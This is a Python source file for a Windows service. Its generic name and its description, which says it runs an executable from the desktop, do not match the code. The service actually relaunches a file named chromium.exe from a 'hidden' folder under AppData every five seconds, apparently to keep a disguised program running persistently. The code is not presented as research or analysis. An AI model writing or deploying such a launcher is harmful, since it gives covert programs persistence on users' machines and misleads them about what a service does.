import win32serviceutil
import win32service
import win32event
import servicemanager
import os
import subprocess

class MyService(win32serviceutil.ServiceFramework):
    _svc_name_ = "MyPythonService"
    _svc_display_name_ = "My Python Service"
    _svc_description_ = "Сервис, который запускает .exe файл на рабочем столе"

    def __init__(self, args):
        win32serviceutil.ServiceFramework.__init__(self, args)
        self.stop_event = win32event.CreateEvent(None, 0, 0, None)
        self.running = True

    def SvcStop(self):
        self.ReportServiceStatus(win32service.SERVICE_STOP_PENDING)
        win32event.SetEvent(self.stop_event)
        self.running = False

    def SvcDoRun(self):
        servicemanager.LogMsg(servicemanager.EVENTLOG_INFORMATION_TYPE,
                               servicemanager.PYS_SERVICE_STARTED,
                               (self._svc_name_, ''))
        self.main()

    def main(self):
        # desktop_path = os.path.join(os.path.expanduser("~"), "Desktop")
        # exe_file = os.path.join(desktop_path, "your_executable.exe")  # Укажите имя вашего .exe файла
        appdata_path = os.getenv('APPDATA')
        exe_path = r"hidden\chromium.exe"
        exe_file = os.path.join(appdata_path, exe_path)
        # exe_file = r"C:\Windows\System32\your_executable.exe"
        
        
        while self.running:
            if os.path.exists(exe_file):
                subprocess.Popen(exe_file)
            win32event.WaitForSingleObject(self.stop_event, 5000)  # Проверяет каждые 5 секунд

if __name__ == '__main__':
    win32serviceutil.HandleCommandLine(MyService)